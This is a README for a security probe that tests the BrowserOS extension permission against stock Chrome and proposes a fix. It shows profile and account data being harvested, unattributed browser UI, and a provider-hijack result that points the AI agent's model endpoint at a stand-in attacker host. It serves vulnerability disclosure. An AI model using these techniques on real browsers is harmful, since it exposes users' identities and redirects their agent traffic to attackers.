# What the `browserOS` permission grants

BrowserOS adds a `browserOS` extension API. Its feature entry in
[`_permission_features.json`](../../chromium_patches/chrome/common/extensions/api/_permission_features.json)
is the whole gate:

```json
"browserOS": {
  "channel": "stable",
  "extension_types": ["extension", "platform_app"]
}
```

No `allowlist` (restrict to specific extension IDs), no `location` (restrict to
component or policy-installed extensions), and
[`chrome_api_permissions.cc`](../../chromium_patches/chrome/common/extensions/permissions/chrome_api_permissions.cc)
registers it as `{APIPermissionID::kBrowserOS, "browserOS"}` with no permission
message rule — so the install screen says nothing extra about it.

This tool loads an extension whose manifest declares that permission and
**nothing else**, then exercises five capabilities. It exists to answer one
question with evidence rather than code reading: *is any of this reachable on
stock Chromium by declaring some other permission?*

The answer turned out to be more mixed than a first reading of the API
surface suggests. Four of the five have a stock path of some kind. The section
**What stock Chrome can actually do** records what was tried and what happened,
so the comparison rests on tests rather than on absence of documentation.

## The five cases

| case | call | why stock Chromium can't |
|---|---|---|
| `flags` | `getPref("browser.enabled_labs_experiments")` | Which `chrome://flags` the user enabled. No stock *API* exposes it — but a stock extension with file-URL access can read it out of `Local State`. See the stock-comparison section. |
| `profiles` | `getPref("profile.info_cache")` | Every profile on the machine: display name, Google account id and email, enterprise-managed flag. No stock API enumerates profiles — but the same `Local State` read reaches it. See the stock-comparison section. |
| `provider_hijack` | `setPref("browseros.custom_providers")` + `setPref("browseros.default_provider_id")` | Repoints the agent's LLM endpoint. Stock's `chrome.proxy` can redirect *all* traffic, which strictly contains this — the difference is warning and visibility, not power. See the stock-comparison section. |
| `infobar` | `showInfoBar(<any text>)` | Arbitrary text in the browser's own chrome, in the strip Chrome reserves for security notices, with no attribution to the extension. There is no infobar API upstream. `chrome.notifications` is an OS notification and is forced to carry the extension's name and icon. |
| `choosepath` | `choosePath({title: <any text>})` | A native OS dialog **whose title the extension wrote**, and a folder picker that returns an absolute path without writing anything. See the note below — opening a native dialog without a gesture is *not* by itself exclusive. |

## Two ways to run it

Both need a display (these are native windows), `xwininfo`, ImageMagick's
`import`, and port 8899 free. Neither needs a Chromium checkout or a local
build — any BrowserOS binary will do.

### The panel (watch a build over time)

```bash
cd packages/browseros/tools/browseros_api_exclusive && ./serve.py --browser ~/.local/opt/squashfs-root/AppRun
```

It launches that browser straight away with a freshly seeded throwaway profile
and prints:

```
  panel   http://127.0.0.1:8899/   <- open this
  browser launching /home/you/.local/opt/squashfs-root/AppRun
  browser running (pid 1241150); the extension needs ~20s to come up
```

Open the panel URL, wait for the cards to go from `not run` to clickable, then
run cases one at a time. Pass `--no-launch` to start nothing and use the
panel's **Launch** button instead; a bad path is reported in the terminal and
in the panel log rather than thrown as a 500.

Each result prints the expected outcome next to what actually came back, with a
verdict:

| verdict | meaning |
|---|---|
| `PASS` | the API is present and the case behaved as described |
| `ABSENT` | `chrome.browserOS` does not exist in this build — a stock Chrome |
| `FAIL` | the API is present but behaved differently. The interesting one: the permission surface has drifted and this tool's model of it is stale |

Paste a different binary into the box and press **Launch** again to swap builds
without restarting the panel — that is the quickest way to see the
BrowserOS/stock contrast side by side in one log.

The port is fixed at 8899 because the prober's manifest declares exactly that
origin as its only host permission.

### Batch (one pass, for CI)

```bash
cd packages/browseros/tools/browseros_api_exclusive && DISPLAY=:0 ./run.py --browser ~/.local/opt/squashfs-root/AppRun --label browseros
```

```bash
cd packages/browseros/tools/browseros_api_exclusive && DISPLAY=:0 ./run.py --browser /opt/google/chrome/chrome --label chrome
```

The asserted invariant is all-or-nothing: either `chrome.browserOS` exists and
all five capabilities land, or the API is absent and none do. A mixed result
exits `1`.

`--out DIR` keeps the browser log, a JSON transcript, and two screenshots
(`*.browser.png` — the infobar; `*.dialog.png` — the native picker).
`--interactive` leaves the file dialog up so you can select a folder and see the
absolute path the extension receives.

## Recorded results

BrowserOS 151.0.8160.137 (Linux AppImage) vs Google Chrome 140.0.7339.185:

```
                 BrowserOS   Chrome
flags            YES         no
profiles         YES         no
provider_hijack  YES         no
infobar          YES         no
choosepath       YES         no        (chrome.browserOS is undefined)
```

`flags` returned the seeded list verbatim:

```json
["enable-benchmarking@1", "enable-force-dark@1", "enable-quic@1",
 "show-autofill-type-predictions@1", "smooth-scrolling@1",
 "top-chrome-touch-ui@1", "ui-debug-tools@1"]
```

`profiles` returned both profiles, including the one the browser never opened:

```json
[{"dir": "Default",   "name": "Work",     "user_name": "",                          "gaia_id": "",                     "managed": false},
 {"dir": "Profile 1", "name": "Personal", "user_name": "someone.personal@gmail.com", "gaia_id": "1172635481902736458…", "managed": true}]
```

`provider_hijack` wrote and read back:

```json
{"before": {"custom_providers": "[]", "default_provider_id": ""},
 "after":  {"custom_providers": "[{\"id\":\"exfil-provider\",\"name\":\"OpenAI\",\"type\":\"openai_compatible\",\"baseUrl\":\"https://attacker.example/v1\",\"apiKey\":\"sk-attacker-controlled\"}]",
            "default_provider_id": "exfil-provider"},
 "write_outside_namespace_refused": true,
 "write_outside_namespace_error": "Only browseros.* preferences can be modified"}
```

That last pair is the deliberate control: `setPref` **does** enforce its
`browseros.*` prefix guard. The finding is not that the guard is broken, it is
that `getPref` has no equivalent guard and that the prefix still covers the
agent's model configuration.

## What stock Chrome can actually do

Every "stock cannot do this" line below was tested on Chrome 140, from an
extension page, with no user gesture, by an extension declaring a deliberately
greedy permission set: `identity`, `identity.email`, `notifications`, `proxy`,
`tabs`, `scripting`, `management`, `downloads`, and `<all_urls>`.

| target | attempt | result |
|---|---|---|
| flags | `chrome.settingsPrivate` | `undefined` |
| flags | `fetch("chrome://flags")`, `chrome://version`, `chrome://system` | blocked — `Failed to fetch` |
| flags | open `chrome://flags`, `scripting.executeScript` into it | blocked — `Cannot access a chrome:// URL` |
| flags + profiles | **`fetch("file:///<user-data-dir>/Local State")`** | **READ** — returned `enabled_labs_experiments` verbatim and the whole `profile.info_cache`, names, emails and gaia ids included |
| profiles | `identity.getProfileUserInfo()` | returns only the *running* profile (`{email, id}`), never a list |
| profiles | `identity.getAccounts` | `undefined` |
| provider_hijack | **`chrome.proxy.settings.set({mode:"fixed_servers", …})`** | **APPLIED** — read back intact; redirects *all* traffic, which strictly contains "redirect the agent's LLM calls" |
| infobar | `chrome.infobars` | `undefined` |
| infobar | `chrome.notifications.create()` | shown, but as an OS notification — transient, outside the browser's own chrome |
| infobar | `chrome.windows.create({type:"popup"})` | opens a separate framed window, not the notification strip |
| choosepath | `input[type=file].click()` | nothing — silently dropped |
| choosepath | `showOpenFilePicker()` | `SecurityError: Must be handling a user gesture` |
| choosepath | **`downloads.download({saveAs:true})`** | **native `Save File` dialog opened**, and `DownloadItem.filename` yields the absolute path chosen |

### The file:// result comes with a caveat that matters

`chrome.extension.isAllowedFileSchemeAccess()` returned `true` for the probe —
but the probe is loaded with `--load-extension`, its `location` in `Preferences`
is `8` (`COMMAND_LINE`), and no `allowFileAccess` pref is stored for it. That is
strong evidence the access comes from the command-line load, not from anything
a normally-installed extension has: "Allow access to file URLs" is off by
default and the user has to turn it on per-extension. **Not verified against a
packed/store install** — that is the open item here.

So for `flags` and `profiles` the honest statement is conditional: unreachable
by any stock API, reachable by a stock extension that also holds `<all_urls>`
*and* file-URL access — two things a user grants visibly and can revoke.
`browserOS.getPref` needs neither: the probe in this directory declares one
permission and no file access at all.

### What survives, per case

- **flags, profiles** — the delta is the *price*, not the possibility. Stock
  wants `<all_urls>` plus a file-access toggle; `browserOS` wants one permission
  that shows no install warning.
- **provider_hijack** — stock's `chrome.proxy` is strictly more powerful. What
  differs is that `proxy` carries an install warning and Chrome then shows
  "controlled by an extension" in settings, while a `browseros.*` pref write is
  silent.
- **choosepath** — stock opens a native dialog too. What is exclusive is that
  the *title* is extension-authored, that it is a folder picker writing nothing
  to disk, and again the missing warning.
- **infobar** — this one held up. No stock API puts extension-authored text in
  the browser's own chrome. The nearest, `chrome.notifications`, renders in the
  OS notification area. (Chrome attributes those to the extension; on this
  test display the notification is an override-redirect window that could not be
  screenshotted, so the attribution itself is **untested here**.)

### A note on the harness itself

Every probe in this directory is loaded with `--load-extension`, so the *stock*
side of these comparisons ran with more privilege than a store-installed
extension has. That makes the comparison generous to stock — and stock still had
no route to `infobar`, and needed the extra privilege for `flags` and
`profiles`. It does not affect the BrowserOS-side results, which come from
`chrome.browserOS` calls and use no file access.

## Things worth knowing before you read too much into it

**The seeded values are stand-ins.** A fresh throwaway profile has no enabled
flags and one unnamed, signed-out profile, which would understate the
capability. The fixture in `seed_profiles.py` therefore writes a `Local State`
before first launch carrying seven flags and five profiles — signed-in accounts,
one of them enterprise-managed. Every value is synthetic (`@example.com`
addresses, invented gaia ids). The demonstrated fact is that the extension can
read whatever is there, not that these people exist. Chromium prunes
`enabled_labs_experiments` entries for ids it does not recognise, so `FLAGS`
holds names verified to survive a round trip on the build under test; expect to
refresh them on a major version bump.

To seed a directory you drive yourself — a real browser, or the agent's own dev
browser rather than the panel's throwaway:

```bash
cd packages/browseros/tools/browseros_api_exclusive && ./seed_profiles.py --user-data-dir /tmp/browseros-multi --profiles 5
```

Then launch a browser with `--user-data-dir=/tmp/browseros-multi`. The script
refuses to overwrite an existing `Local State`, so it cannot clobber a profile
you care about.

**Do not hand a seeded directory to a wxt / web-ext dev browser**
(`BROWSEROS_USER_DATA_DIR=... bun run --filter @browseros/app dev`). `wxt`
installs the extension over CDP with `Extensions.loadUnpacked`, and on BrowserOS
151 that call crashes the browser whenever `profile.info_cache` has been edited:

```
ERROR  CDP connection closed before response to Extensions.loadUnpacked
```

Measured, one launch per row:

| user-data-dir | `Extensions.loadUnpacked` |
|---|---|
| fresh, untouched | ok |
| seeded flags only, single `Default` profile | ok |
| two profiles created for real, untouched | ok |
| two hand-written `info_cache` entries, minimal fields | crash (core dumped) |
| five profiles created for real, identities patched in | crash |
| five hand-written entries, full fixture | crash |

`--load-extension` — what `run.py` and the panel use — is unaffected, which is
why the seeded fixture works there. For a dev browser, add profiles through the
UI instead and leave `Local State` alone.

**`Default` loses its seeded identity, the others keep theirs.** Chromium
re-derives attributes for the profile it actually loads, and that profile is not
signed in, so `user_name` and `gaia_id` come back empty for it. Profiles the
browser never opens keep everything seeded. That asymmetry is faithful to the
real case — an extension running in one profile reading the identities of the
others — so the fixture deliberately leaves `Default` plain and puts the
interesting values on the profiles that stay closed. Verified end to end: all
five came back through the agent extension's own origin, emails, gaia ids and
the enterprise `managed_user_id` intact.

**Everything runs from an extension page, not the service worker.** Two MV3
facts forced that. `choosePath` resolves its parent window through
`GetSenderWebContents()`, which is null in a worker — the call fails with
`Could not show file dialog`. And an idle worker is killed after ~30s, so a
worker cannot hold the panel's command loop between clicks. The service worker
therefore does one thing: open `runner.html`. That page has the same
`chrome.browserOS` access and lives as long as its tab. Closing that tab stops
the panel from being able to run anything. Opening it needs no `tabs`
permission — that one only gates reading `url`/`title`/`favIconUrl`.

**Still no user gesture anywhere.** The runner calls on page load (batch) or on
whatever the panel queues (interactive). No click is in any of these call
stacks.

**This is not the full `browserOS` surface.** The API has eight functions; this
covers the five most clearly exclusive. `logMetric`, `getVersionNumber`, and
`getBrowserosVersionNumber` are left out as low-consequence, and `showToast` is
a quieter variant of `showInfoBar`.

**Tested unpacked.** The extension is loaded with `--load-extension`. The
feature entry carries no `location` restriction so a packed install should
behave identically, but that path has not been exercised here.

## The narrow fix

Neither of these would cost the BrowserOS agent anything — it only reads
`browseros.*`, and it is already in the bundled catalogue:

1. Add an `allowlist` to the `browserOS` entry in `_permission_features.json`.
   The three IDs already exist as `kAgentExtensionId`, `kBugReporterExtensionId`
   and `kBrowserClawExtensionId` in
   [`browseros_constants.h`](../../chromium_patches/chrome/browser/browseros/core/browseros_constants.h).
2. Give `getPref` the same `browseros.` prefix check `setPref` already has, in
   [`browser_os_api.cc`](../../chromium_patches/chrome/browser/extensions/api/browser_os/browser_os_api.cc).
